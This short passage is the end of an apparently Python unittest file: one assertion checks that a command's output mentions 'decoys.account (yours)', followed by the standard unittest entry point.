            self.assertIn("decoys.account (yours)", done.stdout)


if __name__ == "__main__":
    unittest.main()
